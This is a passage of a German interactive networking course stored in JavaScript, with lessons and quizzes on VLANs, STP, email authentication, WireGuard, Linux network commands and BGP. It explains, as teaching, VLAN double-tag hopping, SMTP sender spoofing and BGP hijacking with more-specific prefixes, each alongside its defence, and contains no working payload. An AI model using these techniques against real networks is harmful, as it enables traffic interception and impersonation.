<li>Ein <strong>Trunk</strong> verbindet Switches und trägt viele VLANs. Jeder Rahmen bekommt ein 4 Byte großes <strong>802.1Q-Tag</strong> mit einer 12-Bit-VLAN-ID (1–4094), damit der nächste Switch weiß, wohin er gehört.</li>
</ul>

<h2 id="loops">Redundanz erzeugt Schleifen</h2>
<p>Für Ausfallsicherheit verkabelt man Switches im Ring oder Netz. Aber Ethernet-Rahmen haben <strong>keine TTL</strong>: Ein Broadcast in einer Schleife kreist für immer, und jeder Switch flutet eine frische Kopie aus allen Ports. In Sekunden ist das Netz dicht – ein <strong>Broadcast-Sturm</strong>. Probier es aus: Sende einen Broadcast ohne Spanning Tree, dann schalte es ein.</p>
<div data-widget="vlan"></div>

<h2 id="stp">Spanning Tree Protocol</h2>
<p><strong>STP</strong> (802.1D) lässt eine Topologie mit Schleifen wie einen Baum funktionieren:</p>
<ol>
<li>Die Switches wählen eine <strong>Root-Bridge</strong> (kleinste Bridge-ID = Priorität + MAC).</li>
<li>Jeder andere Switch wählt seinen besten Weg zur Root (seinen <em>Root-Port</em>).</li>
<li>Jedes Segment bekommt einen weiterleitenden <em>Designated Port</em>. Alle übrigen Ports werden <strong>blockiert</strong>.</li>
</ol>
<p>Blockierte Links bleiben als Reserve physisch verbunden. Fällt ein aktiver Link aus, rechnet STP neu und gibt einen Ersatz frei.</p>
${t("Schaltest du im Lab VLANs und STP zusammen ein, siehst du beide Aufgaben nebeneinander: VLANs entscheiden, <em>wer</em> einen Broadcast bekommt – STP sorgt dafür, dass jeder ihn <em>genau einmal</em> bekommt.")}

${e("Rapid STP, PortFast und BPDU Guard",`
<p>Klassisches STP braucht 30–50 Sekunden zum Konvergieren (Listening → Learning → Forwarding). <strong>RSTP</strong> (802.1w) nutzt einen Handshake zwischen Nachbarn und ist in etwa einer Sekunde fertig. <strong>PortFast</strong> lässt Access-Ports zu PCs das Warten überspringen. <strong>BPDU Guard</strong> schaltet einen PortFast-Port ab, wenn plötzlich ein Switch daran auftaucht – so kann niemand mit einem billigen Switch aus der Wanddose zur Root-Bridge werden.</p>`)}
${e("VLAN-Hopping und warum natives VLAN 1 gefährlich ist",`
<p>Auf einem Trunk wird ein <em>natives VLAN</em> ohne Tag gesendet. Ein Angreifer in diesem VLAN kann einen Rahmen mit <strong>zwei</strong> 802.1Q-Tags bauen: Der erste Switch entfernt das äußere (native) Tag und leitet den Rahmen – noch mit dem Opfer-VLAN getaggt – über den Trunk weiter. Abwehr: VLAN 1 nie nutzen, das native VLAN auf eine unbenutzte ID setzen und automatische Trunk-Aushandlung (DTP) auf Access-Ports abschalten.</p>`)}
${e("Rechenzentren: ganz ohne STP",`
<p>Moderne Rechenzentren wollen nicht die Hälfte ihrer Links blockieren. Sie nutzen ein <strong>Leaf-Spine</strong>-Design mit gerouteten Layer-3-Links überall und <strong>ECMP</strong>, um alle Wege gleichzeitig zu nutzen. Mandanten bekommen isolierte Netze über Overlays wie <strong>VXLAN</strong>, das Layer-2-Rahmen in UDP verpackt – mit einer 24-Bit-ID, also 16 Millionen Segmenten statt 4094 VLANs.</p>`)}
`,checks:[{after:"vlan",q:"Wie erreichen Geräte in VLAN 10 Geräte in VLAN 20?",a:["Direkt über den Switch","Über einen Router oder Layer-3-Switch","Überhaupt nie"],c:1,why:"VLANs sind getrennte Broadcast-Bereiche; dazwischen braucht es Routing, und genau dort sitzt die Firewall."},{after:"trunks",q:"Was transportiert ein Trunk-Port?",a:["Viele VLANs, jeder Rahmen mit seiner VLAN-ID markiert","Genau ein VLAN","Nur Broadcasts"],c:0,why:"Das 802.1Q-Tag sagt dem nächsten Switch, zu welchem VLAN ein Rahmen gehört."},{after:"loops",q:"Warum legt eine Schleife ein Switch-Netz in Sekunden lahm?",a:["Ethernet-Rahmen haben keine TTL, Broadcasts kreisen ewig","Switches überhitzen","IP-Adressen gehen aus"],c:0,why:"Jeder Switch flutet jede Kopie erneut: ein Broadcast-Sturm."},{after:"stp",q:"Welcher Switch wird STP-Root-Bridge?",a:["Der mit den meisten Ports","Der mit der niedrigsten Bridge-ID","Der neueste"],c:1,why:"Bridge-ID = Priorität + MAC; die niedrigste gewinnt."}],quiz:[{q:"Warum verursacht eine Schleife zwischen Switches einen Broadcast-Sturm?",a:["Switches haben zu wenig Speicher","Ethernet-Rahmen haben keine TTL, Kopien kreisen und vervielfachen sich endlos","VLAN-Tags werden beschädigt","IP-Adressen kollidieren"],c:1,why:"Ohne Hop-Limit kreisen geflutete Broadcasts endlos, und jeder Switch fügt weitere Kopien hinzu."},{q:"Was trägt ein 802.1Q-Tag?",a:["Die IP-Adresse","Eine 12-Bit-VLAN-ID","Die TTL","Die MAC-Tabelle"],c:1,why:"Das 4-Byte-Tag enthält Prioritätsbits und eine 12-Bit-VLAN-ID (1–4094)."},{q:"Was macht STP mit redundanten Links?",a:["Löscht sie","Blockiert einige Ports, damit die Topologie ein Baum wird","Verteilt Last über alle","Macht Trunks daraus"],c:1,why:"STP blockiert gerade so viele Ports, dass keine Schleifen bleiben, und hält sie als Reserve."}]},{id:"email",level:"apps",icon:"✉️",color:"#ffd166",minutes:11,title:"E-Mail: SMTP, SPF, DKIM, DMARC",summary:"Wie eine Mail ihren Weg findet – und warum Spamschutz im DNS steckt.",body:`
<h2 id="flow">Die Reise einer E-Mail</h2>
<p>E-Mail ist einer der ältesten Internetdienste und funktioniert bis heute wie die Post:</p>
<ol>
<li>Dein Mailprogramm (der <strong>MUA</strong>) liefert die Nachricht per <strong>SMTP</strong> auf Port <strong>587</strong> beim Server deines Anbieters ein – nach dem Login.</li>
<li>Der Server deines Anbieters schaut im DNS nach dem <strong>MX-Eintrag</strong> der Empfänger-Domain: Welcher Server nimmt Mail für sie an?</li>
<li>Er verbindet sich mit diesem Server auf Port <strong>25</strong> und übergibt die Nachricht per SMTP.</li>
<li>Der Empfänger liest sie später per <strong>IMAP</strong> (Port 993) oder im Browser.</li>
</ol>
${n("SMTP ist ein Kurier, der jeden Umschlag annimmt und den Absendernamen darauf nie prüft. SPF, DKIM und DMARC sind der Sicherheitsdienst im Empfängergebäude, der prüft, ob Kurier und Brief wirklich von dem kommen, der draufsteht.")}

<h2 id="smtp">SMTP sprechen</h2>
<p>SMTP ist ein Textprotokoll, das man von Hand tippen könnte:</p>
<pre class="code"><span class="s">S: 220 mx1.mail.example ESMTP</span>
C: EHLO smtp.lovelace.org
<span class="s">S: 250-STARTTLS</span>
C: MAIL FROM:&lt;ada@lovelace.org&gt;
C: RCPT TO:&lt;grace@mail.example&gt;
C: DATA
C: From: Ada &lt;ada@lovelace.org&gt;
C: Subject: Maschinen
C: .
<span class="s">S: 250 OK queued</span></pre>
${r("Nichts in SMTP prüft <code>MAIL FROM</code> oder den <code>From:</code>-Header. Jeder kann behaupten, <code>ceo@bank.example</code> zu sein. Diese Lücke ist der Grund, warum Phishing funktioniert – und warum es die folgenden drei Prüfungen gibt.")}

<h2 id="auth">SPF, DKIM, DMARC</h2>
<ul>
<li><strong>SPF</strong>: Die Domain veröffentlicht im DNS, welche IPs ihre Mails senden dürfen: <code>v=spf1 ip4:198.51.100.0/24 -all</code>.</li>
<li><strong>DKIM</strong>: Der sendende Server <em>signiert</em> Header und Inhalt; der öffentliche Schlüssel liegt im DNS unter <code>selector._domainkey.domain</code>.</li>
<li><strong>DMARC</strong>: die Richtlinie der Domain (<code>p=none / quarantine / reject</code>). Sie verlangt, dass SPF oder DKIM bestehen <em>und</em> zur sichtbaren <code>From:</code>-Domain passen, und fordert Berichte an.</li>
</ul>
<p>Schick drei Mails und beobachte die Prüfungen:</p>
<div data-widget="email"></div>

${e("Warum Weiterleiten SPF bricht, DKIM aber nicht",`
<p>Wenn eine Mailingliste oder ein Weiterleiter deine Mail erneut versendet, kommt sie von <em>deren</em> IP – die steht nicht in deinem SPF-Eintrag, also scheitert SPF. Die DKIM-Signatur reist dagegen <em>mit</em> der Nachricht und bleibt gültig, solange die signierten Header und der Inhalt unverändert sind. Mailinglisten, die eine Fußzeile anhängen, brechen auch DKIM; <strong>ARC</strong> (Authenticated Received Chain) lässt Zwischenstationen die ursprünglichen Ergebnisse bezeugen.</p>`)}
${e("Transportverschlüsselung: STARTTLS und MTA-STS",`
<p>SMTP zwischen Servern wechselt per <code>STARTTLS</code> zu TLS – aber nur <em>opportunistisch</em>: Ein Angreifer in der Mitte kann das STARTTLS-Angebot entfernen und Klartext erzwingen. Mit <strong>MTA-STS</strong> veröffentlicht eine Domain „nutze für meinen MX immer TLS mit gültigem Zertifikat“, und <strong>TLS-RPT</strong> meldet Fehler. Ende-zu-Ende-Verschlüsselung (S/MIME, PGP) ist eine eigene Ebene, die den Inhalt sogar vor den Mailservern schützt.</p>`)}
`,checks:[{after:"flow",q:"Über welchen Port gibt dein Mailprogramm Mails bei deinem Anbieter ab?",a:["25","587","993"],c:1,why:"587 ist die Einlieferung (nach Login); 25 ist Server zu Server, 993 ist IMAP zum Lesen."},{after:"smtp",q:"Was prüft SMTP selbst an der Absenderadresse?",a:["Nichts","Das Passwort","Die DKIM-Signatur"],c:0,why:"Jeder kann jeden Absender behaupten. Deshalb gibt es SPF, DKIM und DMARC."},{after:"auth",q:"Wo findet der empfangende Server den öffentlichen DKIM-Schlüssel?",a:["In der E-Mail selbst","Im DNS der Absender-Domain","Beim Provider des Empfängers"],c:1,why:"Er steht unter selector._domainkey.domain, so kann jeder die Signatur prüfen."}],quiz:[{q:"Welcher DNS-Eintrag sagt Servern, wohin Mail für eine Domain zugestellt wird?",a:["A","MX","PTR","SOA"],c:1,why:"MX-Einträge (Mail eXchanger) listen die Server, die Mail für die Domain annehmen, mit Prioritäten."},{q:"Was prüft SPF?",a:["Die Signatur der Nachricht","Ob die sendende IP für die Domain senden darf","Die Rechtschreibung im Betreff","Ob das Postfach existiert"],c:1,why:"SPF vergleicht die verbundene IP mit der Liste im TXT-Eintrag der Domain."},{q:"Eine weitergeleitete Mail scheitert an SPF, besteht aber DKIM (passend). Was sagt DMARC?",a:["Ablehnen","Bestanden","Quarantäne","Zurück an den Absender"],c:1,why:"DMARC besteht, wenn SPF oder DKIM besteht und zur From:-Domain passt."}]},{id:"vpn",level:"apps",icon:"🔐",color:"#8b7bff",minutes:10,title:"VPNs & WireGuard",summary:"Tunnel, was ein VPN wirklich verbirgt, und wie moderne VPNs wie WireGuard funktionieren.",body:`
<h2 id="tunnel">Ein Tunnel ist ein Paket im Paket</h2>
<p>Ein <strong>VPN</strong> (virtuelles privates Netz) nimmt dein ganzes IP-Paket, verschlüsselt es und packt es als <em>Nutzlast</em> in ein neues Paket an einen VPN-Server. Netze dazwischen sehen nur das äußere Paket: verschlüsseltes UDP zu einem Server. Der Server packt es aus und schickt das innere Paket weiter, als säßest du dort.</p>
${n("Statt eine Postkarte einzuwerfen, legst du sie in eine abgeschlossene Kiste und schickst die Kiste an einen Freund im Ausland, der sie öffnet und die Postkarte von dort abschickt. Die Post hier weiß nur, dass du deinem Freund eine Kiste geschickt hast.")}

<h2 id="sees">Wer sieht was?</h2>
<p>Schalte VPN und HTTPS um und sieh, was jeder Beobachter erfährt:</p>
<div data-widget="vpn"></div>
${t("Ein VPN verschiebt Vertrauen, es schafft es nicht ab. Café und Provider erfahren weniger, aber der VPN-Anbieter sieht jetzt alles, was die vorher gesehen haben. HTTPS bleibt auch im Tunnel wichtig.")}

<h2 id="uses">Zwei Arten von VPN</h2>
<ul>
<li><strong>Fernzugriff (Remote Access)</strong>: Laptop oder Handy verbinden sich ins Firmennetz – oder über einen Privatsphäre-VPN-Anbieter nach draußen.</li>
<li><strong>Site-to-Site</strong>: Zwei Büro-Router halten einen dauerhaften Tunnel, sodass beide LANs übers Internet wie ein Netz wirken.</li>
</ul>

<h2 id="wireguard">WireGuard</h2>
<p><strong>WireGuard</strong> ist ein modernes VPN, das in Linux eingebaut ist – etwa 4 000 Zeilen Code statt Hunderttausender bei älteren Lösungen. Jeder Teilnehmer hat ein Schlüsselpaar; die Konfiguration listet die Gegenstellen, ihre öffentlichen Schlüssel und welche IPs (<code>AllowedIPs</code>) dahinter liegen. Es nutzt genau einen festen Satz moderner Kryptografie (Curve25519, ChaCha20-Poly1305, BLAKE2s) und läuft über UDP, standardmäßig auf Port 51820.</p>
<pre class="code"><span class="c"># /etc/wireguard/wg0.conf auf einem Laptop</span>
[Interface]
PrivateKey = <span class="s">(privater Schlüssel des Laptops)</span>
Address    = 10.8.0.2/32

[Peer]
PublicKey  = <span class="s">(öffentlicher Schlüssel des Servers)</span>
Endpoint   = vpn.example:51820
AllowedIPs = <span class="n">0.0.0.0/0, ::/0</span>   <span class="c"># alles durch den Tunnel schicken</span></pre>

${e("IPsec vs. OpenVPN vs. WireGuard",`
<div class="tbl-wrap"><table class="tbl">
<tr><th></th><th>IPsec</th><th>OpenVPN</th><th>WireGuard</th></tr>
<tr><td>Schicht</td><td>3 (im Kernel)</td><td>Userspace über TLS</td><td>3 (im Kernel)</td></tr>
<tr><td>Transport</td><td>ESP (IP-Protokoll 50), UDP 500/4500</td><td>UDP oder TCP</td><td>UDP</td></tr>
<tr><td>Konfiguration</td><td>komplex, viele Cipher-Optionen</td><td>Zertifikate, viele Optionen</td><td>Schlüssel + AllowedIPs, keine Wahl</td></tr>
<tr><td>Typischer Einsatz</td><td>Site-to-Site, Unternehmen</td><td>Fernzugriff, ältere Setups</td><td>alles Neue</td></tr>
</table></div>`)}
${e("Split Tunnel, MTU und DNS-Lecks",`
<ul>
<li><strong>Split Tunnel</strong>: Nur Firmen-Subnetze gehen durchs VPN (<code>AllowedIPs = 10.0.0.0/8</code>), der Rest direkt. <strong>Full Tunnel</strong>: <code>0.0.0.0/0</code>.</li>
<li><strong>MTU</strong>: Die zusätzlichen äußeren Header (WireGuard fügt etwa 60–80 Byte hinzu) bedeuten, dass innere Pakete kleiner sein müssen. WireGuard nutzt standardmäßig MTU 1420. Falsch eingestellt verschwinden große Pakete.</li>
<li><strong>DNS-Leck</strong>: Fragt dein Gerät weiterhin den DNS-Server des Cafés, sieht jeder, welche Seiten du nachschlägst – obwohl der Verkehr getunnelt ist. Ein guter VPN-Client leitet auch DNS durch den Tunnel.</li>
</ul>`)}
`,checks:[{after:"tunnel",q:"Was sehen die Netze zwischen dir und dem VPN-Server?",a:["Jede Website, die du besuchst","Verschlüsselte Pakete an einen VPN-Server","Gar nichts"],c:1,why:"Das innere Paket steckt verschlüsselt im äußeren."},{after:"sees",q:"Wer sieht mit VPN jetzt das, was vorher dein Provider sah?",a:["Niemand","Die Websites","Der VPN-Anbieter"],c:2,why:"Ein VPN verschiebt das Vertrauen, es schafft es nicht ab."},{after:"uses",q:"Zwei Büros dauerhaft verbunden, ihre LANs wirken wie eines: welcher VPN-Typ?",a:["Site-to-Site","Remote Access","Privatsphäre-VPN"],c:0,why:"Die Router halten einen dauerhaften Tunnel; kein einzelner Nutzer verbindet sich."},{after:"wireguard",q:"Was legt AllowedIPs in einer WireGuard-Konfiguration fest?",a:["Welche Nutzer sich anmelden dürfen","Welche Adressen hinter einem Peer liegen","Welche Websites gesperrt sind"],c:1,why:"Es entscheidet, welcher Verkehr zu welchem Peer durch den Tunnel geht."}],quiz:[{q:"Mit Full-Tunnel-VPN im Café-WLAN – was sieht das Café-Netz?",a:["Jede Seite, die du besuchst","Verschlüsselten Verkehr zum VPN-Server","Deine Passwörter","Gar nichts, nicht einmal Verkehr"],c:1,why:"Alles steckt in verschlüsselten Paketen an den VPN-Server; nur dieses Ziel ist sichtbar."},{q:"Welchen Port und Transport nutzt WireGuard standardmäßig?",a:["TCP 443","UDP 51820","UDP 500","TCP 1194"],c:1,why:"WireGuard läuft über UDP, üblicherweise auf Port 51820."},{q:"Warum verringert ein VPN-Tunnel die nutzbare MTU?",a:["Verschlüsselung komprimiert Daten","Die zusätzlichen äußeren Header brauchen Platz in jedem Paket","VPNs erlauben nur kleine Dateien","Die TTL wird verringert"],c:1,why:"Äußere IP-/UDP-/WireGuard-Header kosten Bytes, also muss das innere Paket kleiner sein, um in die Link-MTU zu passen."}]},{id:"linux-net",level:"pro",icon:"🐧",color:"#ffd166",minutes:14,title:"Linux-Netzwerkbefehle",summary:"ip, ss, dig, curl, tcpdump und traceroute: das Netzwerk aus der Linux-Shell sehen und steuern.",body:`
<h2 id="ip">ip: Adressen, Links und Routen</h2>
<p>Unter Linux hat der Befehl <code>ip</code> (aus <em>iproute2</em>) die alten <code>ifconfig</code>, <code>route</code> und <code>arp</code> abgelöst. Drei Unterbefehle decken den Alltag ab:</p>
<pre class="code"><span class="k">$</span> ip -br addr                 <span class="c"># jede Schnittstelle mit ihren Adressen, je eine Zeile</span>
<span class="c">lo     UNKNOWN  127.0.0.1/8 ::1/128</span>
<span class="c">eth0   UP       192.168.1.42/24 fe80::a00:27ff:fe4e:66a1/64</span>
<span class="k">$</span> ip route                     <span class="c"># die Routing-Tabelle</span>
<span class="c">default via 192.168.1.1 dev eth0 proto dhcp metric 100</span>
<span class="c">192.168.1.0/24 dev eth0 proto kernel scope link src 192.168.1.42</span>
<span class="k">$</span> ip route get 1.1.1.1         <span class="c"># welche Route würde dieses Paket nehmen?</span>
<span class="c">1.1.1.1 via 192.168.1.1 dev eth0 src 192.168.1.42</span>
<span class="k">$</span> ip neigh                     <span class="c"># der ARP- bzw. Nachbar-Cache</span>
<span class="c">192.168.1.1 dev eth0 lladdr 3c:84:6a:11:22:33 REACHABLE</span></pre>
${n("<code>ip addr</code> ist deine Hausnummer, <code>ip route</code> die Liste der Wegweiser vor deiner Tür und <code>ip neigh</code> das Notizbuch, welcher Nachbar in welchem Haus wohnt.")}

<h2 id="ss">ss: Wer lauscht, wer ist verbunden?</h2>
<p><code>ss</code> (Socket-Statistik) hat <code>netstat</code> abgelöst. Die Optionen ergeben ein nützliches Wort: <code>-t</code> TCP, <code>-u</code> UDP, <code>-l</code> lauschend, <code>-n</code> Zahlen statt Namen, <code>-p</code> den Prozess anzeigen.</p>
<pre class="code"><span class="k">$</span> sudo ss -tulpn
<span class="c">Netid State  Local Address:Port  Process</span>
<span class="c">udp   UNCONN 127.0.0.53%lo:53    users:(("systemd-resolve",pid=612))</span>
<span class="c">tcp   LISTEN 0.0.0.0:22          users:(("sshd",pid=901))</span>
<span class="c">tcp   LISTEN 127.0.0.1:5432      users:(("postgres",pid=1180))</span></pre>
${t("<code>0.0.0.0:22</code> lauscht auf jeder Schnittstelle, ist also aus dem Netz erreichbar. <code>127.0.0.1:5432</code> nimmt nur Verbindungen vom eigenen Rechner an. Genau dieses Detail entscheidet, ob eine Datenbank für die ganze Welt offen ist.")}

<h2 id="terminal">Probier es aus</h2>
<p>Das simulierte Terminal kennt die Befehle zur Fehlersuche. Arbeite seine Missionen durch:</p>
<div data-widget="terminal"></div>

<h2 id="toolbox">Der Rest des Werkzeugkastens</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Befehl</th><th>Beantwortet die Frage</th></tr>
<tr><td><code>ping -c 3 host</code></td><td>Ist der Host erreichbar und wie lange dauert ein Hin und Zurück?</td></tr>
<tr><td><code>traceroute host</code> / <code>mtr host</code></td><td>Welche Router liegen auf dem Weg und wo wird es langsam?</td></tr>
<tr><td><code>dig +short example.com A</code></td><td>Was sagt DNS? (<code>@1.1.1.1</code> fragt einen bestimmten Server)</td></tr>
<tr><td><code>curl -v https://host</code></td><td>Antwortet der Webserver? Zeigt TLS- und HTTP-Header.</td></tr>
<tr><td><code>nc -zv host 443</code></td><td>Ist dieser TCP-Port offen?</td></tr>
<tr><td><code>sudo tcpdump -ni eth0 port 53</code></td><td>Welche Pakete sind wirklich auf der Leitung?</td></tr>
</table></div>

${e("Dinge ändern (und dauerhaft machen)",`
<p><code>ip</code> kann das Netzwerk auch ändern, aber nur bis zum nächsten Neustart:</p>
<pre class="code"><span class="k">$</span> sudo ip addr add 10.0.0.5/24 dev eth1
<span class="k">$</span> sudo ip link set eth1 up
<span class="k">$</span> sudo ip route add 10.20.0.0/16 via 10.0.0.1</pre>
<p>Dauerhafte Einstellungen gehören in den Netzwerk-Manager der Distribution: <strong>netplan</strong>-YAML unter Ubuntu, <strong>NetworkManager</strong> (<code>nmcli</code>) auf Desktops oder Dateien für <code>systemd-networkd</code>. Firewall-Regeln übernimmt <strong>nftables</strong> (<code>nft list ruleset</code>), der Nachfolger von iptables.</p>`)}
${e("Netzwerk-Namespaces: So bekommen Container ihr eigenes Netz",`
<p>Ein <strong>Netzwerk-Namespace</strong> ist eine eigene Kopie des ganzen Netzwerk-Stacks: eigene Schnittstellen, Routen und Firewall. Docker und Kubernetes nutzen sie, damit jeder Container nur sein eigenes <code>eth0</code> sieht.</p>
<pre class="code"><span class="k">$</span> sudo ip netns add lab
<span class="k">$</span> sudo ip link add veth0 type veth peer name veth1   <span class="c"># ein virtuelles Kabel</span>
<span class="k">$</span> sudo ip link set veth1 netns lab                  <span class="c"># ein Ende in den Namespace stecken</span>
<span class="k">$</span> sudo ip netns exec lab ip addr                     <span class="c"># einen Befehl darin ausführen</span></pre>`)}
`,checks:[{after:"ip",q:"Welcher Befehl beantwortet „Welchen Weg nähme ein Paket an 1.1.1.1?“",a:["ip route get 1.1.1.1","ip neigh","ip -br addr"],c:0,why:"Er schlägt die Route nach, die der Kernel tatsächlich nehmen würde, mit Gateway und Absenderadresse."},{after:"ss",q:"Ein Dienst lauscht auf 0.0.0.0:22. Wer erreicht ihn?",a:["Jeder, der den Rechner übers Netz erreicht","Nur der Rechner selbst","Niemand"],c:0,why:"0.0.0.0 heißt jede Schnittstelle; 127.0.0.1 hieße nur lokale Programme."},{after:"toolbox",q:"Mit welchem Werkzeug prüfst du, ob ein TCP-Port offen ist?",a:["dig","ping","nc -zv host 443"],c:2,why:"netcat versucht eine TCP-Verbindung; ping kennt gar keine Ports."}],quiz:[{q:"Welcher Befehl zeigt die Linux-Routing-Tabelle?",a:["ip addr","ip route","ss -t","dig"],c:1,why:"`ip route` listet die Routen auf, einschließlich des Standard-Gateways."},{q:"`ss -tulpn` zeigt einen Dienst auf 127.0.0.1:5432. Wer kann sich verbinden?",a:["Jeder im Internet","Nur Programme auf demselben Rechner","Nur das lokale Subnetz","Niemand, er ist geschlossen"],c:1,why:"127.0.0.1 ist die Loopback-Adresse: Nur lokale Prozesse erreichen sie."},{q:"Welches Werkzeug zeigt die tatsächlichen Pakete auf einer Schnittstelle?",a:["tcpdump","ip neigh","curl","ping"],c:0,why:"tcpdump zeichnet Pakete auf und gibt sie aus; Wireshark ist sein grafischer Verwandter."},{q:"Was hat ifconfig und netstat unter modernem Linux ersetzt?",a:["ipconfig und nslookup","ip und ss","nmap und mtr","route und arp"],c:1,why:"iproute2 brachte `ip` (Adressen, Links, Routen) und `ss` (Sockets)."}]},{id:"bgp",level:"pro",icon:"🌐",color:"#4cc9ff",minutes:13,title:"BGP: der Kleber des Internets",summary:"Autonome Systeme, Peering und Transit, Pfadwahl und was passiert, wenn Routen gekapert werden.",body:`
<h2 id="as">Ein Netz aus Netzen</h2>
<p>Das Internet hat keine Mitte. Es besteht aus rund 75 000 unabhängigen Netzen, den <strong>autonomen Systemen</strong> (AS). Jedes wird von einer Organisation betrieben und hat eine <strong>AS-Nummer</strong>: Die Deutsche Telekom ist AS3320, Cloudflare AS13335, Google AS15169. Innerhalb seines AS routet ein Betreiber, wie er will (OSPF, IS-IS). <em>Zwischen</em> den AS gibt es genau ein Protokoll: <strong>BGP</strong>, das Border Gateway Protocol.</p>
${n("Jedes AS ist ein Land mit eigenem Straßennetz. BGP sind die Grenzabkommen: Welcher Nachbar transportiert Verkehr zu welchen Zielen, und zu welchen Bedingungen?")}

<h2 id="announce">Präfixe ankündigen</h2>
<p>Jedes AS <strong>kündigt</strong> seinen Nachbarn die IP-Präfixe an, die ihm gehören. AS13335 sagt zum Beispiel: „Ich habe 104.16.0.0/13“. Die Nachbarn geben die Ankündigung weiter und hängen jeweils ihre eigene AS-Nummer an den <strong>AS-Pfad</strong>. Ein weit entfernter Router lernt vielleicht:</p>
<pre class="code">104.16.0.0/13  via AS3320 AS1299 AS13335
104.16.0.0/13  via AS6939 AS13335         <span class="c"># kürzerer AS-Pfad</span></pre>
<p>Über den AS-Pfad vermeidet BGP auch Schleifen: Ein Router verwirft jede Route, deren Pfad schon seine eigene AS-Nummer enthält.</p>

<h2 id="choose">Einen Pfad wählen</h2>
<p>BGP ist ein <strong>Pfadvektor</strong>-Protokoll und entscheidet zuerst nach <em>Richtlinien</em>, nicht nach Geschwindigkeit. Vereinfachte Reihenfolge:</p>
<ol>
<li>Höchste <strong>Local Preference</strong>: die geschäftliche Entscheidung des Betreibers („nimm die Kundenleitung, die bezahlt uns“).</li>
<li>Kürzester <strong>AS-Pfad</strong>.</li>
<li>Niedrigster <strong>MED</strong>: ein Hinweis des Nachbarn, welchen seiner Eingänge man nutzen soll.</li>
<li>Dann Gleichstandsregeln wie eBGP vor iBGP, nächster Ausgang, niedrigste Router-ID.</li>
</ol>
${t("BGP-Sitzungen laufen über <strong>TCP-Port 179</strong> zwischen zwei konfigurierten Nachbarn. Nichts wird automatisch gefunden; jedes Peering wird von Hand eingerichtet.")}

<h2 id="money">Transit, Peering und Kunden</h2>
<ul>
<li><strong>Transit</strong>: Du bezahlst ein größeres Netz dafür, deinen Verkehr ins gesamte Internet zu tragen.</li>
<li><strong>Peering</strong>: Zwei Netze tauschen kostenlos Verkehr für ihre jeweiligen Kunden aus, oft an einem <strong>Internet-Knoten</strong> (IXP) wie dem DE-CIX in Frankfurt.</li>
<li>Faustregel: Kundenrouten an alle ankündigen, Routen von Peers und Providern aber nur an die eigenen Kunden. Wer das bricht, erzeugt ein <strong>Route Leak</strong>.</li>
</ul>

<h2 id="hijack">Wenn BGP schiefgeht</h2>
<p>BGP glaubt, was die Nachbarn sagen. Kündigt ein AS das Präfix eines anderen an, oder ein <em>spezifischeres</em> (ein /24 in dessen /22 gewinnt, weil Router den längsten Treffer bevorzugen), fließt Verkehr an den falschen Ort. Das ist ein <strong>BGP-Hijack</strong>. Bekannte Fälle: Pakistan Telecom legte 2008 versehentlich YouTube weltweit lahm, und 2021 zog Facebook seine eigenen Routen zurück und verschwand für sechs Stunden aus dem Internet.</p>
${r("Die Abwehr heißt <strong>RPKI</strong>: Eigentümer signieren, welches AS ihre Präfixe ankündigen darf (eine ROA), und Router verwerfen Ankündigungen, die die Prüfung nicht bestehen. Die Verbreitung wächst, ist aber noch nicht flächendeckend.")}

${e("iBGP, Route Reflectors und Anycast",`
<p><strong>eBGP</strong> läuft zwischen AS; <strong>iBGP</strong> verteilt die gelernten Routen an alle Grenzrouter innerhalb eines AS. Weil iBGP Routen nicht zwischen internen Nachbarn weitergibt, setzen große Netze <strong>Route Reflectors</strong> statt eines Vollvermaschung ein.</p>
<p><strong>Anycast</strong> nutzt BGP mit Absicht: Viele Rechenzentren kündigen dasselbe Präfix an (zum Beispiel 1.1.1.1), und jeder Nutzer wird zum nächstgelegenen geleitet. DNS-Root-Server und CDNs funktionieren so.</p>`)}
`,checks:[{after:"as",q:"Was ist ein autonomes System?",a:["Ein selbstfahrender Router","Ein Netz unter einer Organisation, mit eigener AS-Nummer","Eine Art IP-Adresse"],c:1,why:"Das Internet besteht aus rund 75 000 davon, verbunden über BGP."},{after:"announce",q:"Wie verhindert der AS-Pfad Schleifen?",a:["Ein Router verwirft Routen, die schon seine eigene AS-Nummer enthalten","Routen verfallen nach 10 Sekunden","Nur ein AS darf ankündigen"],c:0,why:"Sieht er sich selbst im Pfad, ist die Route schon im Kreis gelaufen."},{after:"choose",q:"Worauf schaut BGP bei der Pfadwahl zuerst?",a:["Die schnellste Leitung","Den kürzesten AS-Pfad","Local Preference, die geschäftliche Wahl des Betreibers"],c:2,why:"BGP entscheidet zuerst nach Richtlinien; die Länge des AS-Pfads kommt erst danach."},{after:"money",q:"Zwei Netze tauschen den Verkehr ihrer Kunden kostenlos aus. Wie heißt das?",a:["Peering","Transit","Route Leak"],c:0,why:"Transit ist bezahlter Zugang zum ganzen Internet; Peering ein kostenloser Austausch, oft an einem Internet-Knoten."}],quiz:[{q:"Was verbindet BGP?",a:["Hosts innerhalb eines LANs","Autonome Systeme","Switch-Ports","DNS-Server mit Resolvern"],c:1,why:"BGP ist das Routing-Protokoll zwischen autonomen Systemen, also zwischen unabhängigen Netzen."},{q:"Ein Angreifer kündigt 203.0.113.0/24 an, das Opfer 203.0.113.0/22. Wohin geht Verkehr an 203.0.113.10?",a:["Zum Opfer, es war zuerst da","Zum Angreifer: Das spezifischere Präfix gewinnt","Er wird gleichmäßig aufgeteilt","Nirgendwohin, die Routen heben sich auf"],c:1,why:"Router nutzen den längsten Präfix-Treffer, also schlägt das /24 das /22. Deshalb funktionieren Hijacks mit spezifischeren Präfixen."},{q:"Welchen Port und welches Transportprotokoll nutzt eine BGP-Sitzung?",a:["UDP 179","TCP 179","TCP 443","UDP 520"],c:1,why:"BGP-Nachbarn sprechen über eine TCP-Verbindung auf Port 179."},{q:"Was schützt vor Ankündigungen von Präfixen, die einem nicht gehören?",a:["TLS","RPKI-Ursprungsprüfung","NAT","DNSSEC"],c:1,why:"Mit RPKI signieren Eigentümer, welches AS ein Präfix ankündigen darf; Router verwerfen ungültige Ankündigungen."}]},{id:"containers",level:"pro",icon:"🐳",color:"#4cc9ff",minutes:14,title:"Docker- & Kubernetes-Netzwerke",summary:"Bridge-Netze, veröffentlichte Ports, Pods, Services und Ingress: wie Container einander finden.",body:`
<h2 id="docker">Jeder Container hat sein eigenes Netz</h2>
